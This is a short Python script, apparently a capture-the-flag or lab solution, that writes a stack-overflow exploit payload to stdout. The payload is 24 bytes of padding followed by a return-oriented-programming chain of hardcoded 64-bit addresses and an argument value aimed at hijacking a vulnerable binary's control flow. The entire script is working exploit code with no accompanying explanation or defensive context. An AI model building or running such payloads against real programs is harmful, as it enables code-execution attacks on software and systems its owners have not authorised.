#!/usr/bin/env python3
import sys
payload=b"A"*16+b"B"*8
payload+=(0x401A33).to_bytes(8,"little")
payload+=(4).to_bytes(8,"little")
payload+=(0x401A40).to_bytes(8,"little")
payload+=(0x401978).to_bytes(8,"little")
payload+=(0x4016E0).to_bytes(8,"little")
sys.stdout.buffer.write(payload+b"\n")
